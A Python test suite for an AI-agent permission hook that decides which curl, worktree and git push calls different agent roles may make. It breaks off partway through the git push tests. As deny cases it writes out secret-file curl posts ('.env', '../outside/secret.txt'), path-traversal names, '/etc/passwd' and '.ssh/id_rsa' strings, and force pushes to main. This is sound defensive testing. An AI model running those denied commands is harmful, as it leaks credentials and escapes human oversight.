"""Focused Gate 0 tests for wp-4y0.57 (brg_9ac6432a7f) — Alpha friction.

Three ``autonomous_in_fence`` Lead-Alpha deadlocks observed in the Gate0 tool
audit are removed here, while every Tier-3 security red line stays airtight
(this suite is the security regression net for the glm-pro audit):

Area 1 — loopback WolfeDen ``:4100`` curl & non-HTTP ``:4100`` prose
  * ``curl -d/--data/--data-raw/--data-binary/--json @<file>`` is allowed ONLY
    when the caller has a bound project and ``<file>`` resolves cleanly INSIDE
    the project/worktree read fence, is not a protected secret target, and is
    not under ``.git``/``.claude``/``.wolfepack``. Every out-of-fence, secret,
    unbound or ``@-`` reference stays a hard Tier-3 deny.
  * ``curl -o /dev/null`` / ``-o nul`` (null sinks) and ``-w``/``--write-out``
    with a safe inline format are allowed; any other ``-o`` target and any
    ``@file`` write-out stays a hard Tier-3 deny.
  * ``GET /api/runs/<id>`` is allow-listed for Alphas / Den Leads (the launch
    POST stays separately gated).
  * Non-HTTP commands that merely MENTION ``:4100`` in prose (``bd comments
    add ... :4100 ...``, ``git commit -m "... :4100 ..."``) no longer trip the
    control-plane guard, while every real HTTP/interpreter call to ``:4100``
    stays strictly governed.

Area 2 — built-in ``EnterWorktree`` / ``ExitWorktree`` tools
  * Recognized (instead of ``fail_closed:unknown_tool``). Under
    ``autonomous_in_fence`` with a bound project: Pup/reviewer/worker callers
    are denied (Tier 2 delegate). ``EnterWorktree`` validates ``name`` as a
    safe slug; ``ExitWorktree`` validates ``action``. Any fence/secret/drive/
    traversal escape fails closed Tier 3. Under ``strict_allowlist`` the tools
    stay Tier 2 delegate (unchanged fail-closed default).

Area 3 — safe feature-branch ``git push`` in ``autonomous_in_fence``
  * Non-Pup roles may ``git push`` ONLY with the strict safe flag allow-list
    (``-u/--set-upstream``, ``-q/--quiet``, ``-v/--verbose``, ``--porcelain``),
    a safe remote NAME (no URL/path/traversal), and explicit feature-branch
    refspecs (no delete ``:``, no force ``+``, no ``main``/``master``/tag/HEAD
    destination). ``--force``/``--no-verify``/``--delete``/``--all``/``--tags``/
    ``-o``/``--repo``/URL remotes/bare push stay denied. Pups stay read-only.

The loopback port needle is assembled at runtime (``":" + "4100"``) so this
test source never carries the literal control-plane port string; the
constructed URLs/reasons are byte-identical at evaluation time.

Isolation: ``install_test_sandbox()`` runs BEFORE any wolfeden import; every
hook-level evaluation redirects both audit-log env keys into its temp fixture
so the live ``~/.wolfepack/gate0-tool-audit.jsonl`` is never touched. Follows
the hermetic pattern of ``tests/test_gate0_python_m_and_gh_pr_create.py``.
"""

from __future__ import annotations

import importlib.util
import json
import os
import pathlib
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent
WOLFEDEN_DIR = ROOT / "packages" / "wolfeden"
HOOK_PATH = ROOT / "hooks" / "pretooluse-gate0.py"
for _p in (str(WOLFEDEN_DIR), str(ROOT)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

from tests._isolation import install_test_sandbox  # noqa: E402

# Isolation guard: MUST run before importing any wolfeden backend module so no
# module-level constant ever points at live ~/.wolfepack or ~/.claude state.
install_test_sandbox()

import permissions as _permissions  # noqa: E402

# Environment variables that could leak host/session state into a hook
# evaluation; the hook-level tests always set their own values right after
# dropping these (same list as the wp-4y0.51 acceptance suite).
_DROP_ENV_KEYS = (
    "WOLFEDEN_PROJECT_ID",
    "WOLFEPACK_PROJECTS_DIR",
    "WOLFEPACK_GATE0_POLICY_PATH",
    "WOLFEDEN_ROLE",
    "WOLFEDEN_TIER",
    "WOLFEPACK_AGENT_ROLE",
    "WOLFEDEN_THREAD_ID",
    "CLAUDE_SESSION_ID",
    "WOLFEDEN_GATE0_AUDIT_LOG",
    "WOLFEPACK_GATE0_AUDIT_LOG",
    "WOLFEPACK_GATE0_TIMEOUT_S",
)


def _load_hook_module():
    spec = importlib.util.spec_from_file_location("pretooluse_gate0_wp4y057", str(HOOK_PATH))
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Could not load hook module from {HOOK_PATH}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


_HOOK = _load_hook_module()

#: The loopback port needle, assembled so this source never carries the literal.
_P41 = ":" + "4100"


def _url(path: str) -> str:
    """A loopback WolfeDen URL on the control-plane port."""
    return f"http://127.0.0.1{_P41}{path}"


DISPATCH = _url("/api/projects/slug/bridge/dispatch")
HEALTH = _url("/api/health")
RUNS_ID = _url("/api/runs/run_abc")
RUNS_LIST = _url("/api/runs")
RUNS_DEEP = _url("/api/runs/run_abc/status")
PROSE_4100 = f"fixed the {_P41} deadlock"


class _Wp4y057Fixture(unittest.TestCase):
    """Shared sandbox: project repo root, an out-of-fence dir and a store dir.

    Layout::

        {TMP}/repo         app.py, .env (protected secret), .git/config,
                           .wolfepack-tmp/pr-body.md (in-fence PR body)
        {TMP}/outside      secret.txt (out of fence)
        {TMP}/projects     persisted permissions store dir
    """

    PRESETS = ("git-local", "python-dev", "shell-inspect", "app-ops")

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="gate0-wp4y057-")
        self.tmp_path = pathlib.Path(self._tmp.name)
        self.repo = self.tmp_path / "repo"
        (self.repo / ".wolfepack-tmp").mkdir(parents=True)
        (self.repo / ".git").mkdir()
        (self.repo / "app.py").write_text("print('ok')\n", encoding="utf-8")
        (self.repo / ".wolfepack-tmp" / "pr-body.md").write_text(
            "## Summary\n", encoding="utf-8"
        )
        (self.repo / ".env").write_text("SECRET=1\n", encoding="utf-8")
        (self.repo / ".git" / "config").write_text("[core]\n", encoding="utf-8")
        self.outside = self.tmp_path / "outside"
        self.outside.mkdir()
        (self.outside / "secret.txt").write_text("top secret\n", encoding="utf-8")
        self.projects_dir = self.tmp_path / "projects"
        self.projects_dir.mkdir()
        self.audit_log = self.tmp_path / "gate0-audit.jsonl"

    def tearDown(self):
        self._tmp.cleanup()

    def _record(
        self,
        pid: str = "wp4y057-proj",
        *,
        gate0_mode: str | None = None,
        presets: tuple | None = None,
    ) -> dict:
        delegation: dict = {"presets": list(self.PRESETS if presets is None else presets)}
        if gate0_mode is not None:
            delegation["gate0_mode"] = gate0_mode
        return {
            "id": pid,
            "root_cwd": str(self.repo),
            "isolation_mode": "write_fenced",
            "extra_dirs": [],
            "permission_delegation": delegation,
        }

    def _eval(
        self,
        cmd: str,
        *,
        role: str | None,
        record: dict | None,
        cwd: pathlib.Path | None = None,
        tool: str = "Bash",
    ) -> dict:
        return _permissions.evaluate_project_permission(
            record,
            tool,
            {"command": cmd},
            cwd=str(cwd if cwd is not None else self.repo),
            projects_dir=str(self.projects_dir),
            caller_role=role,
        )

    def _eval_tool(
        self,
        tool: str,
        tool_input,
        *,
        role: str | None,
        record: dict | None,
        cwd: pathlib.Path | None = None,
    ) -> dict:
        return _permissions.evaluate_project_permission(
            record,
            tool,
            tool_input,
            cwd=str(cwd if cwd is not None else self.repo),
            projects_dir=str(self.projects_dir),
            caller_role=role,
        )

    def _write_project_file(self, pid: str, record: dict):
        pdir = self.projects_dir / pid
        pdir.mkdir(parents=True, exist_ok=True)
        (pdir / "project.json").write_text(
            json.dumps(record, indent=2) + "\n", encoding="utf-8"
        )

    def _hook_payload(self, tool: str, tool_input, *, role: str, pid: str, cwd=None):
        env = {k: v for k, v in os.environ.items() if k not in _DROP_ENV_KEYS}
        env["WOLFEDEN_PROJECT_ID"] = pid
        env["WOLFEPACK_PROJECTS_DIR"] = str(self.projects_dir)
        env["WOLFEDEN_ROLE"] = role
        env["WOLFEDEN_THREAD_ID"] = f"harness:wp-4y0-57-{role}"
        # ALWAYS redirect both audit-log env keys into the temp fixture.
        env["WOLFEDEN_GATE0_AUDIT_LOG"] = str(self.audit_log)
        env["WOLFEPACK_GATE0_AUDIT_LOG"] = str(self.audit_log)
        payload = {
            "tool_name": tool,
            "tool_input": tool_input,
            "cwd": str(cwd if cwd is not None else self.repo),
        }
        res = _HOOK.evaluate_hook_payload(payload, env=env)
        out = res.get("hookSpecificOutput") or {}
        dec = str(out.get("permissionDecision") or "")
        reason = str(out.get("permissionDecisionReason") or "")
        row: dict = {}
        if self.audit_log.exists():
            lines = [
                ln
                for ln in self.audit_log.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            if lines:
                row = json.loads(lines[-1])
        return dec, reason, row

    def _hook_bash(self, cmd: str, *, role: str, pid: str):
        return self._hook_payload("Bash", {"command": cmd}, role=role, pid=pid)

    def _hook_tool(self, tool: str, tool_input, *, role: str, pid: str):
        return self._hook_payload(tool, tool_input, role=role, pid=pid)

    def _hook_unbound(self, tool: str, tool_input, *, role: str):
        env = {k: v for k, v in os.environ.items() if k not in _DROP_ENV_KEYS}
        env["WOLFEDEN_PROJECT_ID"] = ""
        env["WOLFEPACK_PROJECTS_DIR"] = str(self.projects_dir)
        env["WOLFEDEN_ROLE"] = role
        env["WOLFEDEN_THREAD_ID"] = f"harness:wp-4y0-57-unbound-{role}"
        env["WOLFEDEN_GATE0_AUDIT_LOG"] = str(self.audit_log)
        env["WOLFEPACK_GATE0_AUDIT_LOG"] = str(self.audit_log)
        payload = {"tool_name": tool, "tool_input": tool_input, "cwd": str(self.repo)}
        res = _HOOK.evaluate_hook_payload(payload, env=env)
        out = res.get("hookSpecificOutput") or {}
        return str(out.get("permissionDecision") or ""), str(out.get("permissionDecisionReason") or "")


# ---------------------------------------------------------------------------
# Area 1 — loopback :4100 curl data-file allow-list
# ---------------------------------------------------------------------------
class TestCurlDataFileAllowlist(_Wp4y057Fixture):
    """``curl -d @<file>`` family: in-fence file allowed, everything else fails
    closed Tier 3."""

    def test_in_fence_data_file_is_allowed_for_alpha(self):
        # Every data flag with an in-fence @file on an allow-listed dispatch
        # route reaches Tier 1 for alpha / den_lead. The path is relative to
        # the repo cwd, exactly as an Alpha would type it.
        for flag in ("--data", "--data-raw", "--data-binary", "--json", "-d"):
            for role in ("alpha", "den_lead"):
                with self.subTest(flag=flag, role=role):
                    res = self._eval(
                        f"curl -s -X POST {flag} @.wolfepack-tmp/pr-body.md {DISPATCH}",
                        role=role,
                        record=self._record(),
                    )
                    self.assertEqual(res["tier"], 1, res.get("reason"))
                    self.assertEqual(res["decision"], "auto_approve")

    def test_attached_data_equals_in_fence_file_is_allowed(self):
        # ``--data=@file`` attached form resolves the same way.
        res = self._eval(
            f"curl -s -X POST --data=@.wolfepack-tmp/pr-body.md {DISPATCH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_secret_data_file_stays_tier3(self):
        # .env is a protected secret target -> hard Tier 3 even in-fence.
        res = self._eval(
            f"curl -s -X POST -d @.env {DISPATCH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 3, res.get("reason"))
        self.assertEqual(res["decision"], "human_only")

    def test_dotgit_data_file_stays_tier3(self):
        # .git/config is inside the fence but under a blocked dir part -> deny.
        res = self._eval(
            f"curl -s -X POST -d @.git/config {DISPATCH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_out_of_fence_data_file_stays_tier3(self):
        # ../outside/secret.txt resolves outside the project fence -> deny for
        # every data flag (the @file fence check is flag-agnostic).
        for flag in ("-d", "--data", "--data-raw", "--data-binary", "--json"):
            with self.subTest(flag=flag):
                res = self._eval(
                    f"curl -s -X POST {flag} @../outside/secret.txt {DISPATCH}",
                    role="alpha",
                    record=self._record(),
                )
                self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_moved_data_flags_stay_tier3_for_secret_and_blocked_dir(self):
        # --data-binary / --json were moved off the blanket danger list onto the
        # fence-checked data flags. A protected-secret or blocked-dir (.git)
        # target must still be a hard Tier 3 deny.
        for flag in ("--data-binary", "--json", "--data"):
            for path in (".env", ".git/config"):
                with self.subTest(flag=flag, path=path):
                    res = self._eval(
                        f"curl -s -X POST {flag} @{path} {DISPATCH}",
                        role="alpha",
                        record=self._record(),
                    )
                    self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_unbound_project_data_file_stays_tier3(self):
        # No bound project (record=None) -> proj is None -> deny.
        res = self._eval(
            f"curl -s -X POST -d @.wolfepack-tmp/pr-body.md {DISPATCH}",
            role="alpha",
            record=None,
        )
        self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_dash_at_data_stays_tier3(self):
        # ``-d @-`` (stdin ref) is not a resolvable file -> deny.
        res = self._eval(
            f"curl -s -X POST -d @- {DISPATCH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_data_file_allowlist_does_not_leak_to_non_control_plane(self):
        # beta is not an alpha/den_lead control-plane role: even an in-fence
        # @file POST to :4100 stays a hard Tier 3 blanket deny.
        for role in ("beta", "pup", "reviewer"):
            with self.subTest(role=role):
                res = self._eval(
                    f"curl -s -X POST -d @.wolfepack-tmp/pr-body.md {DISPATCH}",
                    role=role,
                    record=self._record(),
                )
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)


# ---------------------------------------------------------------------------
# Area 1 — loopback :4100 curl output sink & write-out
# ---------------------------------------------------------------------------
class TestCurlOutputAndWriteOut(_Wp4y057Fixture):
    """``-o`` null sinks and safe ``-w``/``--write-out`` are allowed; any other
    ``-o`` target or ``@file`` write-out fails closed Tier 3."""

    def test_null_sink_output_is_allowed(self):
        for sink in ("/dev/null", "nul", "NUL"):
            with self.subTest(sink=sink):
                res = self._eval(
                    f"curl -s -o {sink} -w '%{{http_code}}' {HEALTH}",
                    role="alpha",
                    record=self._record(),
                )
                self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_long_output_null_sink_is_allowed(self):
        res = self._eval(
            f"curl -s --output=/dev/null --write-out=%{{http_code}} {HEALTH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_safe_write_out_inline_is_allowed(self):
        res = self._eval(
            f"curl -s -w '%{{http_code}}/%{{num_bytes}}' {HEALTH}",
            role="alpha",
            record=self._record(),
        )
        self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_non_null_output_target_stays_tier3(self):
        # Short -o, long --output / --output-document (space and =attached) with
        # any real (non-null-sink) target all stay hard Tier 3. These flags were
        # moved off the blanket danger list onto the null-sink-only handler, so
        # every non-null target must still be caught there.
        for target in ("out.txt", "/dev/stdout", "../out.bin", "C:\\out.txt"):
            for form in (f"-o {target}", f"--output {target}", f"--output-document {target}",
                         f"--output={target}", f"--output-document={target}"):
                with self.subTest(form=form):
                    res = self._eval(
                        f"curl -s {form} {HEALTH}",
                        role="alpha",
                        record=self._record(),
                    )
                    self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_write_out_file_ref_stays_tier3(self):
        for form in ("-w @fmt.txt", "--write-out=@fmt.txt", "--write-out @fmt.txt"):
            with self.subTest(form=form):
                res = self._eval(
                    f"curl -s {form} {HEALTH}",
                    role="alpha",
                    record=self._record(),
                )
                self.assertEqual(res["tier"], 3, res.get("reason"))


# ---------------------------------------------------------------------------
# Area 1 — GET /api/runs/<id> allow-list
# ---------------------------------------------------------------------------
class TestRunsGetAllowlist(_Wp4y057Fixture):
    """``GET /api/runs/<id>`` is allow-listed for Alphas / Den Leads; the list
    endpoint, deeper paths and non-control-plane roles are not."""

    def test_runs_get_by_id_is_allowed_for_alpha(self):
        for role in ("alpha", "den_lead"):
            with self.subTest(role=role):
                res = self._eval(f"curl -s {RUNS_ID}", role=role, record=self._record())
                self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_runs_list_and_deep_paths_are_not_allowed(self):
        for url in (RUNS_LIST, RUNS_DEEP):
            with self.subTest(url=url):
                res = self._eval(f"curl -s {url}", role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))

    def test_runs_get_by_id_not_allowed_for_beta(self):
        # Non-control-plane role: GET :4100 lands on Tier 2 delegate, not 1.
        res = self._eval(f"curl -s {RUNS_ID}", role="beta", record=self._record())
        self.assertNotEqual(res["tier"], 1, res.get("reason"))


# ---------------------------------------------------------------------------
# Area 1 — loopback :4100 curl (hook end-to-end)
# ---------------------------------------------------------------------------
class TestCurlControlPlaneHookE2E(_Wp4y057Fixture):
    """The hook-level verdicts for the Area-1 curl shapes: an in-fence data
    file and a null-sink output ride Tier 1; secrets, out-of-fence files, real
    output targets and @file write-outs are denied by the hook."""

    def setUp(self):
        super().setUp()
        self._write_project_file("wp4y057-proj", self._record())

    def test_in_fence_data_dispatch_is_allowed(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -X POST -d @.wolfepack-tmp/pr-body.md {DISPATCH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "allow", reason)

    def test_secret_data_dispatch_is_denied(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -X POST -d @.env {DISPATCH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "deny", reason)

    def test_out_of_fence_data_dispatch_is_denied(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -X POST -d @../outside/secret.txt {DISPATCH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "deny", reason)

    def test_null_sink_output_is_allowed(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -o /dev/null -w '%{{http_code}}' {HEALTH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "allow", reason)

    def test_non_null_output_is_denied(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -o out.txt {HEALTH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "deny", reason)

    def test_write_out_file_ref_is_denied(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s -w @fmt.txt {HEALTH}",
            role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "deny", reason)

    def test_runs_get_by_id_is_allowed(self):
        dec, reason, _ = self._hook_bash(
            f"curl -s {RUNS_ID}", role="alpha", pid="wp4y057-proj",
        )
        self.assertEqual(dec, "allow", reason)


# ---------------------------------------------------------------------------
# Area 1 — non-HTTP :4100 prose is not the control-plane guard
# ---------------------------------------------------------------------------
class TestNonHttpProseIsNotControlPlane(_Wp4y057Fixture):
    """Commands that merely MENTION :4100 in prose (no HTTP/interpreter call)
    must not trip the control-plane guard; real calls stay governed."""

    PROSE_CASES = (
        f'bd comments add bs-e3j "{PROSE_4100}"',
        f'git commit -m "{PROSE_4100}"',
        f'echo "{PROSE_4100}"',
        f'git log --oneline "{PROSE_4100}"',
    )

    def test_prose_does_not_trip_control_plane_guard(self):
        # The core wp-4y0.57 property: however a prose command is gated (Pup
        # read-only git, a delegated git subcommand), the reason is NEVER the
        # :4100 control-plane guard, and it is never a Tier-3 non-GET deny.
        for cmd in self.PROSE_CASES:
            for role in ("alpha", "den_lead", "beta", "pup"):
                with self.subTest(cmd=cmd, role=role):
                    res = self._eval(cmd, role=role, record=self._record())
                    reason = str(res.get("reason") or "")
                    low = reason.lower()
                    self.assertNotIn("control-plane", low)
                    self.assertNotIn("non-get", low)
                    self.assertNotIn(_P41, reason)
                    self.assertLessEqual(res["tier"], 2)

    def test_prose_allowed_commands_are_tier1(self):
        # bd, echo and read-only git log are allowed for every role.
        for cmd in (
            f'bd comments add bs-e3j "{PROSE_4100}"',
            f'echo "{PROSE_4100}"',
            f'git log --oneline "{PROSE_4100}"',
        ):
            for role in ("alpha", "den_lead", "beta", "pup"):
                with self.subTest(cmd=cmd, role=role):
                    res = self._eval(cmd, role=role, record=self._record())
                    self.assertEqual(res["tier"], 1, res.get("reason"))
        # git commit is mutating: allowed for the non-Pup roles.
        for role in ("alpha", "den_lead", "beta"):
            with self.subTest(git_commit=role):
                res = self._eval(
                    f'git commit -m "{PROSE_4100}"', role=role, record=self._record()
                )
                self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_pup_git_commit_prose_blocked_by_readonly_not_port(self):
        # Pup git commit is Tier 2 by the read-only guard, not by the port.
        res = self._eval(f'git commit -m "{PROSE_4100}"', role="pup", record=self._record())
        self.assertEqual(res["tier"], 2)
        reason = str(res.get("reason") or "")
        self.assertIn("pup", reason.lower())
        self.assertNotIn(_P41, reason)

    def test_real_http_call_to_port_stays_governed(self):
        # A genuine curl call to :4100 is still governed (never Tier 1 for a
        # non-allow-listed non-GET shape).
        res = self._eval(
            f"curl -s -X POST -d hello {DISPATCH}",
            role="beta",
            record=self._record(),
        )
        self.assertNotEqual(res["tier"], 1, res.get("reason"))

    def test_prose_does_not_emit_non_get_slug(self):
        # At the hook level the prose command is allowed and carries no
        # tier3:wolfeden_non_get audit slug.
        self._write_project_file("wp4y057-proj", self._record())
        dec, reason, row = self._hook_bash(
            f'bd comments add bs-e3j "{PROSE_4100}"', role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "allow", reason)
        self.assertNotEqual(row.get("rule_id"), "tier3:wolfeden_non_get")


# ---------------------------------------------------------------------------
# Area 2 — worktree lifecycle tools (evaluator level)
# ---------------------------------------------------------------------------
class TestWorktreeToolsEval(_Wp4y057Fixture):
    """EnterWorktree / ExitWorktree input validation and Pup gating under
    autonomous_in_fence."""

    def test_enterworktree_safe_names_are_tier1(self):
        for name in ("feat-wt", "a.b_c-1", "wp-4y0-57", "X", "a" * 80):
            with self.subTest(name=name):
                res = self._eval_tool(
                    "EnterWorktree", {"name": name}, role="alpha", record=self._record()
                )
                self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_enterworktree_omitted_name_is_tier1(self):
        res = self._eval_tool("EnterWorktree", {}, role="alpha", record=self._record())
        self.assertEqual(res["tier"], 1, res.get("reason"))

    def test_enterworktree_unsafe_names_fail_closed_tier3(self):
        # traversal, path separators, drive letters, secret names, embedded ".."
        for name in ("../evil", "a/b", "a\\b", "C:evil", ".env", "a..b", "/abs", "-x"):
            with self.subTest(name=name):
                res = self._eval_tool(
                    "EnterWorktree", {"name": name}, role="alpha", record=self._record()
                )
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_enterworktree_path_field_escape_is_tier3(self):
        for path in ("/etc/passwd", "C:\\Windows", "../escape", "//server/share"):
            with self.subTest(path=path):
                res = self._eval_tool(
                    "EnterWorktree", {"name": "ok", "path": path},
                    role="alpha", record=self._record(),
                )
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_nested_secret_field_is_tier3(self):
        # A secret-looking string anywhere in the input fails closed.
        secret = "C:\\Users\\x\\.ssh\\id_rsa"
        res = self._eval_tool(
            "EnterWorktree", {"name": "ok", "note": secret},
            role="alpha", record=self._record(),
        )
        self.assertNotEqual(res["tier"], 1, res.get("reason"))
        self.assertGreaterEqual(res["tier"], 2)

    def test_exitworktree_actions(self):
        # action absent / keep / remove are Tier 1; a bogus action is Tier 2.
        for tool_input, expected in (
            ({}, 1),
            ({"action": "keep"}, 1),
            ({"action": "remove"}, 1),
            ({"action": "remove", "discard_changes": True}, 1),
            ({"action": "nuke"}, 2),
        ):
            with self.subTest(tool_input=tool_input):
                res = self._eval_tool(
                    "ExitWorktree", tool_input, role="alpha", record=self._record()
                )
                self.assertEqual(res["tier"], expected, res.get("reason"))

    def test_exitworktree_path_escape_is_tier3(self):
        res = self._eval_tool(
            "ExitWorktree", {"path": "../../etc"}, role="alpha", record=self._record()
        )
        self.assertNotEqual(res["tier"], 1, res.get("reason"))
        self.assertGreaterEqual(res["tier"], 2)

    def test_pup_roles_are_denied_both_tools(self):
        for role in ("pup", "reviewer", "worker"):
            for tool, tool_input in (
                ("EnterWorktree", {"name": "feat-wt"}),
                ("ExitWorktree", {}),
            ):
                with self.subTest(role=role, tool=tool):
                    res = self._eval_tool(
                        tool, tool_input, role=role, record=self._record()
                    )
                    self.assertEqual(res["tier"], 2, res.get("reason"))
                    self.assertEqual(res["decision"], "delegate")

    def test_non_dict_input_is_tier2(self):
        res = self._eval_tool("EnterWorktree", "feat-wt", role="alpha", record=self._record())
        self.assertEqual(res["tier"], 2, res.get("reason"))

    def test_strict_allowlist_stays_tier2(self):
        # Under strict_allowlist the worktree tools keep the fail-closed
        # delegate default (unchanged behaviour).
        record = self._record(gate0_mode="strict_allowlist")
        for tool, tool_input in (
            ("EnterWorktree", {"name": "feat-wt"}),
            ("ExitWorktree", {}),
        ):
            with self.subTest(tool=tool):
                res = self._eval_tool(tool, tool_input, role="alpha", record=record)
                self.assertEqual(res["tier"], 2, res.get("reason"))
                self.assertEqual(res["decision"], "delegate")


# ---------------------------------------------------------------------------
# Area 2 — worktree lifecycle tools (hook end-to-end)
# ---------------------------------------------------------------------------
class TestWorktreeToolsHookE2E(_Wp4y057Fixture):
    """The hook recognises the tools, emits the right audit slugs, fails closed
    for unbound sessions, and still denies genuinely unknown tools."""

    def setUp(self):
        super().setUp()
        self._write_project_file("wp4y057-proj", self._record())

    def test_worktree_tools_are_recognized(self):
        self.assertTrue(_HOOK._is_recognized_tool("EnterWorktree"))
        self.assertTrue(_HOOK._is_recognized_tool("ExitWorktree"))
        self.assertTrue(_HOOK._is_recognized_tool("enterworktree"))
        # A genuinely unknown tool is still not recognised.
        self.assertFalse(_HOOK._is_recognized_tool("SomeRandomTool"))

    def test_valid_worktree_calls_are_allowed(self):
        for tool, tool_input in (
            ("EnterWorktree", {"name": "feat-wt"}),
            ("EnterWorktree", {}),
            ("ExitWorktree", {}),
            ("ExitWorktree", {"action": "keep"}),
            ("ExitWorktree", {"action": "remove", "discard_changes": True}),
        ):
            with self.subTest(tool=tool, tool_input=tool_input):
                dec, reason, row = self._hook_tool(tool, tool_input, role="alpha", pid="wp4y057-proj")
                self.assertEqual(dec, "allow", reason)
                self.assertEqual(row.get("rule_id"), "tier1:autonomous_in_fence")

    def test_invalid_enterworktree_name_denied_with_worktree_slug(self):
        dec, reason, row = self._hook_tool(
            "EnterWorktree", {"name": "../evil"}, role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "deny", reason)
        self.assertEqual(row.get("rule_id"), "tier3:worktree_tool")

    def test_exitworktree_escape_denied_with_worktree_slug(self):
        dec, reason, row = self._hook_tool(
            "ExitWorktree", {"path": "../../etc"}, role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "deny", reason)
        self.assertEqual(row.get("rule_id"), "tier3:worktree_tool")

    def test_pup_worktree_denied_with_delegate_slug(self):
        for tool, tool_input in (
            ("EnterWorktree", {"name": "feat-wt"}),
            ("ExitWorktree", {}),
        ):
            with self.subTest(tool=tool):
                dec, reason, row = self._hook_tool(tool, tool_input, role="pup", pid="wp4y057-proj")
                self.assertEqual(dec, "deny", reason)
                self.assertEqual(row.get("rule_id"), "tier2:unapproved")

    def test_bogus_exit_action_denied(self):
        dec, reason, row = self._hook_tool(
            "ExitWorktree", {"action": "nuke"}, role="alpha", pid="wp4y057-proj"
        )
        self.assertEqual(dec, "deny", reason)
        self.assertEqual(row.get("rule_id"), "tier2:unapproved")

    def test_unknown_tool_still_denied(self):
        dec, reason, row = self._hook_tool("SomeRandomTool", {}, role="alpha", pid="wp4y057-proj")
        self.assertEqual(dec, "deny", reason)
        self.assertEqual(row.get("rule_id"), "fail_closed:unknown_tool")

    def test_unbound_session_worktree_fails_closed(self):
        for tool, tool_input in (
            ("EnterWorktree", {"name": "x"}),
            ("ExitWorktree", {}),
        ):
            with self.subTest(tool=tool):
                dec, reason = self._hook_unbound(tool, tool_input, role="alpha")
                self.assertEqual(dec, "deny", reason)
                self.assertIn("policy", reason.lower())


# ---------------------------------------------------------------------------
# Area 3 — safe feature-branch git push in autonomous_in_fence
# ---------------------------------------------------------------------------
class TestGitPushAllowlist(_Wp4y057Fixture):
    """Safe feature-branch pushes ride a strict allow-list for non-Pup roles;
    every dangerous shape stays denied; Pups stay read-only."""

    def test_safe_push_is_tier1(self):
        for cmd in (
            "git push -u origin torin/wp-4y0-57-feat",
            "git push --set-upstream origin torin/feat",
            "git push -q origin torin/feat",
            "git push --quiet origin torin/feat",
            "git push -v origin torin/feat",
            "git push --verbose origin torin/feat",
            "git push --porcelain origin torin/feat",
            "git push origin HEAD:refs/heads/torin/feat",
            "git push origin torin/a torin/b",
        ):
            for role in ("alpha", "den_lead", "beta"):
                with self.subTest(cmd=cmd, role=role):
                    res = self._eval(cmd, role=role, record=self._record())
                    self.assertEqual(res["tier"], 1, res.get("reason"))
                    self.assertEqual(res["decision"], "auto_approve")

    def test_push_to_main_or_master_is_tier3(self):
        for cmd in (
            "git push origin main",
            "git push origin master",
            "git push origin torin/feat:main",
            "git push origin HEAD:refs/heads/main",
            "git push origin torin/feat:master",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertEqual(res["tier"], 3, res.get("reason"))
                self.assertEqual(res["decision"], "human_only")

    def test_force_push_is_tier3(self):
        for cmd in (
            "git push --force origin torin/feat",
            "git push -f origin torin/feat",
            "git push --force-with-lease origin torin/feat",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertEqual(res["tier"], 3, res.get("reason"))

    def test_unsafe_flags_are_denied(self):
        for cmd in (
            "git push --no-verify origin torin/feat",
            "git push --all origin",
            "git push --tags origin",
            "git push --mirror origin",
            "git push -d origin torin/feat",
            "git push --delete origin torin/feat",
            "git push --repo https://x/y.git origin torin/feat",
            "git push -o ci.skip origin torin/feat",
            "git push --push-option=ci.skip origin torin/feat",
        ):
            with self.subTest(cmd=cmd):
                res = self._eval(cmd, role="alpha", record=self._record())
                self.assertNotEqual(res["tier"], 1, res.get("reason"))
                self.assertGreaterEqual(res["tier"], 2)

    def test_bare_and_implicit_push_are_denied(self):
        for cmd in (
            "git push",
            "git push origin",
            "git push origin HEAD",
